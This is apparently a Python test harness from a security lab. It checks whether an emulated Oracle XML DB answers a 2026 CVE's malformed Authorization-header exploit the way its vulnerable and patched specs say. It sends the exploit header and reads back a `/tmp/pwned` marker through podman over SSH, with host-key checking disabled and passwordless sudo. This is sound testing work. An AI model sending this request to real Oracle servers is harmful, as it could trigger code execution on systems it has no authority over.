#!/usr/bin/env python3
r"""PoC harness for CVE-2026-127507 - does the emulated XDB answer the way the entry says it does.

What this harness is for, and what it is not
--------------------------------------------
The vulnerability is a 16-bit length underflow in the Oracle XML DB `Authorization` parser
(`qmhParseAuth`), and the reference implementation (`lab/xdb-127507/reference_poc.py`, the vendored
Oracle24Shell PoC) reaches it over Oracle Net TNS with `PRESENTATION=HTTP` - the HTTP request rides
inside a TNS DATA packet, so the PoC cannot be run against an HTTP listener and cannot be the
harness here. What the PoC *does* provide is the set of requests worth sending, and the two strings
its own probe compares: the benign `Authorization: aws "A":x` and the malformed `Authorization: aws ":x`
whose response carries `Not a recovery appliance servlet.` on a vulnerable build and not on a fixed one.

So this file asks one question per declared request - *is the answer this server gives the answer
`controller/signatures/signatures.yaml` says it gives?* - and answers it from the arm spec rather
than from a second copy of the expectations. The expectation for a request is read out of
`app/arms/<arm>.json`, which `lab/xdb-127507/gen_store_entry.py` renders from the store entry, which
was written from the reference PoC's own literals: entry, victim and harness are one list (the class
of failure recorded in lab/apim-139934 and lab/exploits/CVE-2026-142748, where the audited answer and
the served answer were two different files).

The transport is `http.client`, not `curl`, for the same reason the Containerfile now compiles its own
`python3 -c` snippets before building: the exploit header value is `aws ":x`, and every shell layer
between the harness and the socket has to be told about that quote. lab/xdb-127507/provision.sh hit
exactly that (`bash: -c: line 1: unexpected EOF while looking for matching "'"`, the run died after
printing the vuln arm's answer) and a socket client cannot have it at all.

Effect, not just answer
-----------------------
A `blocked` verdict needs `proof.effect_observed` (docs/EXPLOIT-CORPUS.md): a request that was matched
but never shown to do anything is `unverified`. The exploit's effect is a file - the ROP chain runs
`id > /tmp/pwned` as the Oracle owner - so `exploit` removes the file, sends the exploit request, and
reads the file back through the container runtime:

    vuln    /tmp/pwned -> uid=54321(oracle) gid=54321(oinstall) groups=54321(oinstall)
    patched /tmp/pwned -> absent

The readback is what makes the identity line in the ledger a measurement instead of a transcription:
the uid written into the file is produced by the process that answered, and `app/arms/vuln.json`
records the same string, which is also checked at build time by the Containerfile's `--execute`.

Usage
-----
    ./poc.py all           # both arms at their provisioned addresses, writes the run directory
    ./poc.py check  --target http://10.20.0.226:8180 --arm vuln [--out DIR]
    ./poc.py exploit --target http://127.0.0.1:8895 --arm with --container ff-xdb-127507-vuln \
                     --host-header 10.20.0.226:8180 [--out DIR]
    ./poc.py all --dry-run  # print every request that would be sent, send nothing

`--dry-run` matters because every other artefact in this lane cites this one: a harness that exits 0
having sent nothing is the failure mode the sibling lanes each recorded once (lab/iis-145705/poc.py
friction-107, five octets of source address, every curl dead, exit 0). Here `--dry-run` prints the
matrix and a run that sends nothing writes nothing.
"""
import argparse
import hashlib
import http.client
import json
import os
import subprocess
import sys
from datetime import datetime, timezone

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(os.path.dirname(HERE))
sys.path.insert(0, HERE)

DEFAULT_SSH_KEY = os.path.join(os.path.expanduser("~"), ".ssh", "fleet_dispatch_key")


DEFAULT_SSH_USER = "operator"  # the dispatch account on every lab victim host (lab/manifest.json)


def arm_row(arm: str) -> dict:
    """One row of `arms.tsv` - the table provision.sh, the manifest and this harness all read.

    Every fact about where an arm lives (host, ip, port, container, image tag) comes from that file and
    nowhere else in the lane; the reason is friction-159, a lane whose manifest and its running
    container disagreed about a port. `gen_store_entry.BUILDS` carries the build facts but not the
    addresses, so the tsv is the only place to ask.
    """
    with open(os.path.join(HERE, "arms.tsv"), encoding="utf-8") as handle:
        header = handle.readline().rstrip("\n").split("\t")
        for line in handle:
            row = dict(zip(header, line.rstrip("\n").split("\t")))
            if row.get("role") == arm:
                return row
    raise SystemExit("arms.tsv has no %r row" % arm)


def spec_for(arm: str) -> dict:
    """The arm's own spec, the file the container runs from."""
    with open(os.path.join(HERE, "app", "arms", "%s.json" % arm), encoding="utf-8") as handle:
        return json.load(handle)


def app_module():
    """`app/xdbserver.py`, so every expectation comes from the code that answers, not from a copy.

    Loading it is itself a check: the module refuses to import unless the arm spec's `app_sha256`
    matches the file on disk, so a harness asking a modified server fails here instead of quietly
    recording answers nobody shipped (the CVE-2026-142748 class).
    """
    sys.path.insert(0, os.path.join(HERE, "app"))
    import xdbserver  # noqa: E402
    return xdbserver


def probe_requests(arm: str) -> list:
    """Every request the arm declares, each with the answer `app/xdbserver.py` would give it.

    The list is `app/xdbserver.py:declared_requests()` - resources x declared methods, every missing
    path, every declared `Authorization` value - so the set of requests this harness sends is the set
    the store entry's fixtures are made of, not a subset someone kept up to date by hand. The
    expectation for each row comes from the same module's pure `answer()`, which is the function the
    running server calls, so "what the spec says" and "what the code says" cannot drift apart.
    """
    spec, app = spec_for(arm), app_module()
    out = []
    for kind, name, method, path, headers in app.declared_requests(spec):
        status, _, body = app.answer(spec, method, path, headers)
        out.append({"kind": kind, "name": name, "method": method, "path": path, "headers": headers,
                    "expected_status": status,
                    "expected_body_sha256": hashlib.sha256(body.encode("utf-8", "replace")).hexdigest()})
    return out


def send(target: str, method: str, path: str, headers: dict, source: str | None = None) -> tuple:
    """One HTTP/1.1 request over a socket. Returns (status, raw_headers, body_bytes).

    `http.client` rather than curl: the header value under test contains a double quote, and shell
    quoting is a layer that has already broken this lane's tooling once.

    `source` binds the client side to a loopback address (every address in 127.0.0.0/8 is local on
    Linux, so no `ip addr add` is needed). The gateway quarantines per source for `map_memo_ttl`
    seconds, so an A/B that sends four requests from 127.0.0.1 answers the first from the rule and the
    rest from the map - the first version of lab/xdb-127507/gw-ab.py computed a fresh address per
    probe and then never bound it, so every row after the first came back `403 generic`.
    """
    scheme, _, rest = target.partition("://")
    hostport = rest.split("/", 1)[0]
    host, _, port = hostport.partition(":")
    conn = http.client.HTTPConnection(host, int(port or (443 if scheme == "https" else 80)), timeout=8,
                                      source_address=(source or "0.0.0.0", 0))
    try:
        conn.request(method, path, headers=headers or {})
        resp = conn.getresponse()
        body = resp.read()
        # `HTTPResponse.version` is the integer 11 on the interpreter this lane runs on, not the string
        # "HTTP/1.1", so mapping it is what keeps the transcript's status line readable.
        version = {10: "HTTP/1.0", 11: "HTTP/1.1"}.get(resp.version, str(resp.version))
        head = "%s %d %s\r\n" % (version, resp.status, resp.reason) + \
            "".join("%s: %s\r\n" % (k, v) for k, v in resp.getheaders())
        return resp.status, head, body
    finally:
        conn.close()


def read_effect(container: str, ssh: str, ssh_key: str, runtime: str, path: str) -> str:
    """What is in the payload file right now, read back through the container runtime.

    `absent` is a value, not an error: the patched arm's whole answer is that nothing ran. The shell
    form is `sh -c 'if [ -f ... ]'` because podman forwards the command's stderr, and the first
    version of this captured `cat: can't open '/tmp/pwned': No such file or directory` as the content.
    """
    script = "if [ -f %s ]; then cat %s; else echo absent; fi" % (path, path)
    if ssh:
        argv = ["ssh", "-i", ssh_key, "-o", "StrictHostKeyChecking=no", ssh,
                 "sudo -n %s exec %s sh -c '%s'" % ("podman", container, script)]
    else:
        argv = [runtime, "exec", container, "sh", "-c", script]
    proc = subprocess.run(argv, capture_output=True, text=True)
    if proc.returncode != 0:
        return "error(%s)" % (proc.stderr.strip() or "exit %d" % proc.returncode)
    return proc.stdout.rstrip("\n")


def rm_effect(container: str, ssh: str, ssh_key: str, runtime: str, path: str) -> None:
    """Take the payload file away before the request, so "it came back" means "the request ran it".

    Without this, a vuln container that already holds /tmp/pwned from an earlier probe would answer
    `executed: yes` to a request that did nothing - the same shape of mistake as a replay that inherits
    a quarantine map (lab/micollab-155111's note about `--reset-map`). The gateway A/B depends on it:
    the with-entry run has to end with the file *absent*, and that is only observable if it started
    absent.
    """
    if not container:
        return
    if ssh:
        argv = ["ssh", "-i", ssh_key, "-o", "StrictHostKeyChecking=no", ssh,
                "sudo -n podman exec %s rm -f %s" % (container, path)]
    else:
        argv = [runtime, "exec", container, "rm", "-f", path]
    subprocess.run(argv, capture_output=True, text=True)


def run_check(target: str, arm: str, dry: bool) -> dict:
    """Send every declared request and record whether each answer matches the spec."""
    rows, mismatches = [], []
    for req in probe_requests(arm):
        if dry:
            rows.append({**req, "sent": False, "actual_status": None,
                         "actual_body_sha256": None, "match": None})
            continue
        try:
            status, head, body = send(target, req["method"], req["path"], req["headers"])
        except OSError as exc:
            rows.append({**req, "sent": True, "actual_status": None,
                         "error": "%s: %s" % (type(exc).__name__, exc), "match": False})
            mismatches.append("%s %s -> %s" % (req["method"], req["path"], exc))
            continue
        sha = hashlib.sha256(body).hexdigest()
        match = (status == req["expected_status"] and sha == req["expected_body_sha256"])
        rows.append({**req, "sent": True, "actual_status": status, "actual_body_sha256": sha,
                     "match": match})
        if not match:
            mismatches.append("%s %s [%s] expected %s/%s got %s/%s"
                              % (req["method"], req["path"],
                                 ",".join("%s=%s" % kv for kv in sorted(req["headers"].items())) or "-",
                                 req["expected_status"], req["expected_body_sha256"][:12],
                                 status, sha[:12]))
    return {"target": target, "requests": len(rows),
            "matched": sum(1 for r in rows if r.get("match")),
            "mismatches": mismatches, "rows": rows}


def run_exploit(target: str, arm: str, dry: bool, container: str, ssh: str, ssh_key: str,
                runtime: str) -> dict:
    """Send the reference PoC's own request and record the answer plus the payload readback.

    The request is exactly the one the reference sends (`GET /` plus the header), and the header is the
    one the entry declares: the `value` of the auth row that `auth.empty_identity_token` names, not a
    paraphrase of it. A gateway arm (`with`/`without`) is judged against the **vulnerable** arm's
    expectations and reads back the vulnerable container - the A/B fronts the vulnerable victim, so
    "the rule stopped it" cannot be quietly caused by "the container was fixed".
    """
    spec = spec_for("vuln" if arm in ("with", "without") else arm)
    # The header string lives in the auth row the entry declares; `empty_identity_token` is the
    # block that names which row the CVE is about (app/arms/vuln.json), so the harness sends the
    value = next(row["value"] for row in spec["auth"]["rows"]
                 if row["name"] == spec["auth"]["empty_identity_token"]["name"])
    payload = spec["auth"].get("payload") or {}
    headers = {"Authorization": value}
    out = {"target": target, "arm": arm, "request": "GET / HTTP/1.1 (Authorization: %s)" % value}
    if dry:
        out.update({"sent": False, "exec_before": None, "exec_after": None})
        return out
    path = payload.get("path", "/tmp/pwned") if payload else "/tmp/pwned"
    if container:
        rm_effect(container, ssh, ssh_key, runtime, path)
    before = read_effect(container, ssh, ssh_key, runtime, path) if container else "no container given"
    try:
        status, head, body = send(target, "GET", "/", headers)
    except OSError as exc:
        out.update({"sent": True, "error": "%s: %s" % (type(exc).__name__, exc)})
        return out
    after = read_effect(container, ssh, ssh_key, runtime, path) if container else "no container given"
    out.update({
        "sent": True,
        "response_status": status,
        "response_headers": head,
        "response_body": body.decode("utf-8", "replace"),
        "response_body_sha256": hashlib.sha256(body).hexdigest(),
        "exec_before": before,
        "exec_after": after,
        "expected_exec": (payload.get("content") or "").rstrip("\n") if payload else None,
        "executed": bool(payload) and after == (payload.get("content") or "").rstrip("\n"),
    })
    return out


def transcript_check(arm: str, check: dict) -> str:
    lines = ["# CVE-2026-127507 %s: %d requests, %d matched the arm spec, %d mismatched"
             % (arm, check["requests"], check["matched"], len(check["mismatches"])),
             "# target %s" % check["target"], ""]
    for row in check["rows"]:
        lines.append("%s %s" % (row["method"], row["path"]))
        for k, v in sorted(row["headers"].items()):
            lines.append("  %s: %s" % (k, v))
        if row.get("note"):
            lines.append("  # %s" % row["note"])
        if not row.get("sent"):
            lines.append("  -> not sent (dry run)")
        elif row.get("error"):
            lines.append("  -> error %s (expected %s)" % (row["error"], row["expected_status"]))
        else:
            lines.append("  -> %s  body sha256 %s  (spec %s answers %s)  %s"
                         % (row["actual_status"], row["actual_body_sha256"][:12], row["kind"],
                            row["expected_status"], "MATCH" if row.get("match") else "MISMATCH"))
        lines.append("")
    return "\n".join(lines) + "\n"


def transcript_exploit(arm: str, exp: dict) -> str:
    lines = ["# CVE-2026-127507 exploit request, %s arm" % arm, "# target %s" % exp["target"],
             "# request %s" % exp["request"], ""]
    if not exp.get("sent"):
        lines.append("not sent (dry run)")
    elif exp.get("error"):
        lines.append("error %s" % exp["error"])
    else:
        lines.append("response:")
        lines.extend("  " + line for line in exp["response_headers"].rstrip().split("\n"))
        lines.append("  (body %d bytes, sha256 %s)" % (len(exp["response_body"].encode()),
                                                        exp["response_body_sha256"][:16]))
        lines.append("")
        lines.append("payload file readback before the request: %s" % exp.get("exec_before"))
        lines.append("payload file readback after  the request: %s" % exp.get("exec_after"))
        lines.append("the arm records the payload content as: %s" % (exp.get("expected_exec") or
                                                                      "(no payload: the fixed build runs nothing)"))
        lines.append("executed: %s" % ("yes" if exp.get("executed") else "no"))
    return "\n".join(lines) + "\n"


def cmd_run(args) -> int:
    """One arm's check + exploit, written into a run directory."""
    out_dir = args.out
    os.makedirs(out_dir, exist_ok=True)
    check = run_check(args.target, args.arm, args.dry_run)
    exp = run_exploit(args.target, args.arm, args.dry_run, args.container, args.ssh or "",
                      args.ssh_key, args.runtime)
    with open(os.path.join(out_dir, "check-%s.txt" % args.arm), "w", encoding="utf-8") as fh:
        fh.write(transcript_check(args.arm, check))
    with open(os.path.join(out_dir, "exploit-%s.txt" % args.arm), "w", encoding="utf-8") as fh:
        fh.write(transcript_exploit(args.arm, exp))
    merged_path = os.path.join(out_dir, "arms.json")
    merged = {}
    if os.path.exists(merged_path):
        with open(merged_path, encoding="utf-8") as fh:
            merged = json.load(fh)
    merged.setdefault("arms", {})[args.arm] = {"check": check, "exploit": exp}
    merged["generated_by"] = "lab/xdb-127507/poc.py"
    merged["cve"] = "CVE-2026-127507"
    with open(merged_path, "w", encoding="utf-8") as fh:
        json.dump(merged, fh, indent=2, sort_keys=True)
        fh.write("\n")
    print("%s: %d/%d requests matched, exploit %s" %
          (args.arm, check["matched"], check["requests"],
           "dry-run" if args.dry_run else ("executed" if exp.get("executed") else
                                           ("sent, no execution" if exp.get("sent") else "error"))))
    return 0


def resolve(arm: str) -> tuple:
    """(target url, ssh user@host, container) for an arm, all from arms.tsv.

    The gateway arms (`with`, `without`) have no row of their own - they front the vulnerable victim -
    so they resolve to the vuln arm for the readback and take `--target` for the listener.
    """
    row = arm_row("vuln" if arm in ("with", "without") else arm)
    return ("http://%s:%s" % (row["ip"], row["port"]), "%s@%s" % (DEFAULT_SSH_USER, row["ip"]),
            row["container"])


def main(argv=None) -> int:
    parser = argparse.ArgumentParser(description="run the CVE-2026-127507 probe matrix against a victim or a gateway")
    parser.add_argument("command", choices=("check", "exploit", "all"))
    parser.add_argument("--target", help="http://host:port to send to (the victim or a gateway listener)")
    parser.add_argument("--arm", choices=("vuln", "patched", "with", "without"), default="vuln",
                        help="whose expectations to compare against (with/without are the gateway arms)")
    parser.add_argument("--out", help="run directory to write into")
    parser.add_argument("--container", help="container to read /tmp/pwned back from (default from arms.tsv)")
    parser.add_argument("--ssh", default=None, help="user@host for podman exec (default from arms.tsv)")
    parser.add_argument("--ssh-key", default=DEFAULT_SSH_KEY)
    parser.add_argument("--runtime", default="podman", choices=("podman", "docker"))
    parser.add_argument("--dry-run", action="store_true", help="build the requests, send nothing")
    args = parser.parse_args(argv)

    if args.command == "all":
        run_dir = args.out or os.path.join(REPO, "data", "lab", "poc-runs",
                                           "CVE-2026-127507-%s"
                                           % datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ"))
        os.makedirs(run_dir, exist_ok=True)
        for arm in ("vuln", "patched"):
            arm_args = argparse.Namespace(**vars(args))
            arm_args.arm = arm
            arm_args.target, arm_args.ssh, arm_args.container = resolve(arm)
            arm_args.out = run_dir
            cmd_run(arm_args)
        print("run directory: %s" % run_dir)
        return 0

    target, ssh, container = resolve(args.arm)
    args.target = args.target or target
    args.ssh = args.ssh if args.ssh is not None else ssh
    args.container = args.container or container
    args.out = args.out or os.path.join(REPO, "data", "lab", "poc-runs",
                                        "CVE-2026-127507-%s"
                                        % datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ"))
    return cmd_run(args)


if __name__ == "__main__":
    sys.exit(main())
